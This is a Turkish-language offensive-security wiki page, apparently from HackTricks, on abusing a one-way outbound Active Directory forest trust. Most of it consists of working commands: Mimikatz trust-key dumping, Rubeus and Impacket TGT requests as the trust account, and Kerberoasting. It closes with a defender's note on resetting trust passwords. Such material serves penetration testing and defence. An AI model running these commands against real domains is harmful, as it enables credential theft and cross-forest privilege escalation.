# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Harici Orman Etki Alanı - Tek Yönlü (Giden)

{{#include ../../banners/hacktricks-training.md}}

Bu senaryoda **etki alanınız** , **farklı bir etki alanı/ormandaki** sorumlulara bazı **ayrıcalıkları** **güvenir** .

## <span class="translation-source-anchor" id="enumeration"></span>Numaralandırma

### <span class="translation-source-anchor" id="outbound-trust"></span>Giden Güven İlişkisi

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

AD modülüne erişiminiz varsa, **Trusted Domain Object (TDO)** nesnesini doğrudan da inceleyin. Bu, daha sonra kolay yolun **FSP/grup kötüye kullanımı** mı yoksa **güven hesabı kötüye kullanımı** mı olduğuna karar verirken ihtiyaç duyacağınız ham LDAP tabanlı güven ilişkisi verilerini sağlar:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

`CN=ForeignSecurityPrincipals` içindeki yabancı sorumlulara nerelerde erişim verildiğini de numaralandırmalısınız. Yaygın fırsatlar şunlardır:

- Geçerli etki alanınızdaki bir sunucuda/DC'de **yerel yönetici** olmak
- Kullanıcılar/bilgisayarlar/GPO'lar üzerinde ACL'leri bulunan bir **özel etki alanı grubuna** üyelik
- Daha sonra güven yapılandırması izin veriyorsa [RBCD](resource-based-constrained-delegation.md)'ye dönüşebilecek **bilgisayar nesnelerini** değiştirme hakları

## <span class="translation-source-anchor" id="trust-account-attack"></span>Güven Hesabına Saldırı

Etki alanı/orman **B** 'den etki alanı/orman **A** 'ya tek yönlü güven ilişkisi oluşturulduğunda (**B, A'ya güvenir**), **B** için **A** içinde bir **güven hesabı** oluşturulur. **A**'nın giden güven ilişkisi açısından bunun yararı şudur: Daha sonra **B** 'yi (güvenen tarafı) ele geçirirseniz, oradaki güven sırrını dökebilir ve `B$` olarak kimlik doğrulayarak **A** 'ya geri bağlanabilirsiniz.<sup>[[1]](#references)</sup>

Burada anlaşılması gereken kritik nokta, söz konusu güven hesabının parolasının ve Kerberos materyalinin, **güvenen** etki alanındaki bir Etki Alanı Denetleyicisinden şu komut kullanılarak çıkarılabilmesidir:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Bu yöntem işe yarar; çünkü **güvenilen** etki alanında oluşturulan güven hesabı etkin bir güvenlik sorumlusudur ve sonuçta oradaki sıradan bir etki alanı kullanıcısının temel haklarına sahip olur. Bu, LDAP'ı numaralandırmaya, bilet istemeye ve sonraki ayrıcalık yükseltme yolunu bulmaya başlamak için genellikle yeterlidir.<sup>[[1]](#references)</sup>

`ext.local` etki alanının **güvenen** , `root.local` etki alanının ise **güvenilen** olduğu bir senaryoda, `root.local` içinde `EXT$` adlı bir kullanıcı hesabı oluşturulur. `ext.local` içindeki güven anahtarlarının dökümü, `root.local`'a karşı `root.local\EXT$` olarak kullanılabilecek kimlik bilgilerini ortaya çıkarır:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Ardından, `root.local` içinde `root.local\EXT$` olarak kimlik doğrulamak için çıkarılan **RC4** anahtarını kullanın:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Sonra bu sorumlu olarak güvenilen etki alanını numaralandırın; örneğin `root.local` içindeki yüksek değerli bir SPN'ye Kerberoast uygulayın:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Linux'tan

**RC4** güven hesabı anahtarını kurtardıysanız, aynı yöntemi Linux'ta Impacket ile uygulayabilirsiniz:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

**RC4** kabul edilmezse kurtarılan **açık metin parolasına** (veya türetilmiş **AES** anahtarlarına) geri dönün ve bu ilk erişim noktasından olağan [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) ve [Kerberoast](kerberoast.md) iş akışlarını kullanın.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Anahtar materyaliyle ilgili dikkat edilmesi gerekenler

**Güven anahtarlarını** **güven hesabı kimlik bilgileriyle** karıştırmayın:<sup>[[1]](#references)</sup>

- Tek yönlü bir güvende her iki taraf da bir **TDO** depolar; ancak gerçek **`EXT$` kullanıcı hesabı yalnızca güvenilen etki alanında bulunur**.
- Geçerli güven hesabı parolası, TDO güven sırrında (`NewPassword` / geçerli güven anahtarı) yansıtılır.
- **RC4** güven anahtarı, güven hesabı olarak `asktgt` ile yeniden kullanılması en kolay artefakttır; varsayılan kurulumlarda bu genellikle çalışan şifreleme türüdür, çünkü güven hesabının `msDS-SupportedEncryptionTypes` değeri çoğunlukla boştur.
- **AES güven anahtarlarını** düşünüyorsanız, tuz değerleri farklı olduğundan bunların güven hesabı AES anahtarlarıyla birbirinin yerine kullanılamayacağını unutmayın.

Dolayısıyla bu sayfadaki teknik için dökümü alınmış **RC4** materyalini ya da kurtarılmış **açık metin** parolayı tercih edin.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Açık metin güven parolasını toplama

Önceki akışta **açık metin parola** yerine güven karması kullanılmıştı (bu parola da **mimikatz tarafından dökülür**).<sup>[[1]](#references)</sup>

Açık metin parola, mimikatz'ın \[ CLEAR ] çıktısı onaltılık biçimden dönüştürülerek ve null baytları `\x00` kaldırılarak elde edilebilir:<sup>[[1]](#references)</sup>

![Güven Hesabı Saldırısı - Açık metin güven parolasını toplama: Açık metin parola, mimikatz'ın ( CLEAR ) çıktısı onaltılık biçimden dönüştürülerek ve null...](<../../images/image (938).png>)

Bazen bir güven ilişkisi oluşturulurken kullanıcının güven için bir parola girmesi gerekir. Bu gösterimde anahtar, dolayısıyla insanlar tarafından okunabilir olan özgün güven parolasıdır. Anahtar döndükçe (varsayılan: her 30 günde bir) açık metin genellikle insanlar tarafından okunamaz hâle gelir; ancak teknik olarak kullanılabilir durumda kalır.<sup>[[1]](#references)</sup>

Açık metin parola, güven hesabı olarak normal kimlik doğrulaması yapmak için, güven hesabının Kerberos gizli anahtarıyla bir TGT istemeye alternatif olarak kullanılabilir. Burada, `ext.local` etki alanından `root.local` sorgulanarak `Domain Admins` üyeleri bulunuyor:<sup>[[1]](#references)</sup>

![Güven Hesabı Saldırısı - Açık metin güven parolasını toplama: Açık metin parola, güven hesabı olarak normal kimlik doğrulaması yapmak için, TGT istemeye alternatif olarak kullanılabilir...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Uygulamadaki kısıtlamalar

> [!WARNING]
> Güven hesapları kullanımı zahmetli sorumlulardır. **RUNAS / konsol / RDP** gibi etkileşimli oturum açma yöntemleri burada beklenen yol değildir ve **NTLM** kimlik doğrulama girişimleri `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT` hatasıyla başarısız olabilir. Bunun yerine **Kerberos ağ oturum açmalarını** (`asktgt`, LDAP, CIFS, Kerberoast) planlayın.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Kalıcı erişim / temizleme notu

Savunma ekibi, güvenen etki alanının ele geçirildiğini fark ederse `netdom trust ... /resetOneSide ...` ile güven sırrını **her iki tarafta da** değiştirmelidir. Bir operatör açısından bunun önemi şudur: **elle sıfırlama eski güven materyalini hemen geçersiz kılar**; normal güven parolası döndürme işlemi ise geçiş sırasında geçerli/önceki değerleri korur.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Etki alanları arasında güvenlik sınırı olarak SID filtresi mi? (Bölüm 7) – Güven hesabı saldırısı – güvenenden güvenilene](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [AD Ormanını Kurtarma – Güven parolasını sıfırlama](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
